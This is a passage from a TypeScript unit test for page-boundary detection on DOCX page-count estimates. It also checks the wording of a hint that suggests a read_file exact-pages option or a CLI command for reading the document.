    // Pure boundary condition unit coverage (85%-115% and >=2 pages with <=20% last page).
    const makeEst = (estimatedPagesFloat: number, minPages: number, maxPages: number, lastPageFillPct: number) =>
      ({
        paragraphs: 10,
        bodyWords: 100,
        cjkChars: 0,
        latinWords: 100,
        tables: 0,
        tableRows: 0,
        images: 0,
        explicitPageBreaks: 0,
        layout: { paperName: 'A4', marginCm: 2.54, fontSizePt: 11, lineSpacingLabel: '1.15x', spaceAfterPt: 6, hasPageNumbers: false },
        pages: {
          kind: 'estimated' as const,
          minPages,
          maxPages,
          paperName: 'A4',
          marginCm: 2.54,
          fontSizePt: 11,
          lineSpacingLabel: '1.15x',
          lastPageFillPct,
          estimatedPagesFloat
        }
      })

    expect(isDocxPageBoundaryEstimate(makeEst(0.84, 1, 1, 84))).toBe(false)
    expect(isDocxPageBoundaryEstimate(makeEst(0.85, 1, 1, 85))).toBe(true)
    expect(isDocxPageBoundaryEstimate(makeEst(1.15, 2, 2, 15))).toBe(true)
    expect(isDocxPageBoundaryEstimate(makeEst(1.2, 2, 2, 20))).toBe(true)
    expect(isDocxPageBoundaryEstimate(makeEst(1.55, 2, 2, 55))).toBe(false)
    expect(isDocxPageBoundaryEstimate(makeEst(2.12, 2, 3, 12))).toBe(true)
    expect(formatCreateDocumentExactPagesHint(makeEst(2.12, 2, 3, 12), 'report.docx', false)).toContain(
      'ask read_file with exact_pages for the real number'
    )
    expect(formatCreateDocumentExactPagesHint(makeEst(2.12, 2, 3, 12), 'report.docx', true)).toContain(
      'pelago bot doc read --file report.docx --exact-pages for the real number'
    )
  })
})
